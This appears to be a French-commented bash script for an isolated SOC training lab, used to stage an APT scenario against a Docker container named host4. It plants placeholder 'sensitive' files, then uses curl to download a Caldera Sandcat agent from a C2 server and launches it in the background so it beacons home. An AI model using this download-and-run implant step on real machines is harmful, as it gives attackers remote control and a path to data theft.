#!/usr/bin/env bash
# Préparation de la victime host4 pour le scénario APT.
#
# À lancer simplement depuis l'hôte (racine du dépôt) :
#
#   ./scripts/attaque/apt-victim-setup.sh
#
# Le script se réinjecte lui-même dans le conteneur de la victime via
# « docker exec » ; il reste aussi compatible avec l'ancien usage
# (docker exec -i secres-soc-host4 bash -s < scripts/attaque/apt-victim-setup.sh).
#
# Étapes modélisées :
#   1. dépôt de fausses données « sensibles » (cible de l'exfiltration) ;
#   2. récupération de l'agent Sandcat depuis le serveur C2 distant
#      (= téléchargement de la charge utile du phishing / « malware ») ;
#   3. exécution de l'agent, qui prend contact avec le C2 (Command & Control).
#
# Aucune donnée réelle : contenu factice, laboratoire isolé.
set -euo pipefail

# --- Configuration ---
readonly VICTIM_HOST="host4"               # nom d'hôte attendu à l'intérieur du conteneur
readonly VICTIM_CTR="secres-soc-host4"     # nom du conteneur côté hôte (préfixe-labo-noeud)
readonly C2_SERVER="http://203.0.113.50:8888"
readonly AGENT_GROUP="red"
readonly DATA_DIR="/opt/donnees-sensibles"
readonly AGENT_PATH="/tmp/sandcat"

refuse() { echo "REFUS : $1" >&2; exit 2; }

# --- Réinjection automatique dans la victime ---
# Si l'on n'est pas déjà à l'intérieur de host4, on relance ce même script dans
# le conteneur via docker exec. À l'intérieur, uname vaut "host4" : on saute ce
# bloc et on exécute directement la charge utile ci-dessous.
if [ "$(uname -n)" != "$VICTIM_HOST" ]; then
    command -v docker >/dev/null 2>&1 \
        || refuse "à lancer depuis l'hôte (docker requis) ou à l'intérieur de $VICTIM_HOST."
    docker inspect "$VICTIM_CTR" >/dev/null 2>&1 \
        || refuse "conteneur $VICTIM_CTR introuvable (le labo est-il démarré ?)."
    echo "Hôte détecté : injection du scénario dans $VICTIM_CTR via docker exec..."
    exec docker exec -i "$VICTIM_CTR" bash -s < "$0"
fi

echo "[1/3] Dépôt des fausses données sensibles dans $DATA_DIR"
mkdir -p "$DATA_DIR"
cat > "$DATA_DIR/clients.csv" <<'EOF'
id,nom,email,iban
1,Donnee Factice,factice1@example.invalid,FR00 0000 0000 0000
2,Donnee Factice,factice2@example.invalid,FR00 1111 1111 1111
EOF
cat > "$DATA_DIR/identifiants.txt" <<'EOF'
# FICHIER FACTICE DE LABORATOIRE - aucune valeur réelle
admin:motdepasse-factice
vpn:cle-factice
EOF
echo "ATTENTION : contenu factice destiné au labo mini-SOC." > "$DATA_DIR/LISEZMOI.txt"

echo "[2/3] Récupération de l'agent depuis le C2 ($C2_SERVER)"
# Idempotence : arrêter un agent déjà lancé (sinon le binaire reste « Text file
# busy » et ne peut pas être réécrit), puis supprimer l'ancien binaire.
pkill -f "$AGENT_PATH" 2>/dev/null || true
sleep 1
rm -f "$AGENT_PATH" 2>/dev/null || true
# Modélise l'ouverture d'une pièce jointe de phishing qui télécharge la charge.
curl -s -X POST \
    -H "file:sandcat.go" \
    -H "platform:linux" \
    "$C2_SERVER/file/download" > "$AGENT_PATH"
chmod +x "$AGENT_PATH"
if [ ! -s "$AGENT_PATH" ]; then
    refuse "agent vide : le serveur C2 est-il démarré et joignable depuis host4 ?"
fi

echo "[3/3] Exécution de l'agent (prise de contact avec le C2, groupe '$AGENT_GROUP')"
setsid nohup "$AGENT_PATH" -server "$C2_SERVER" -group "$AGENT_GROUP" \
    > /tmp/sandcat.log 2>&1 &
sleep 2
echo "Agent lancé (PID $!). Journal : /tmp/sandcat.log"
echo "Vérifiez l'enregistrement de l'agent dans l'interface Caldera ou via l'API."
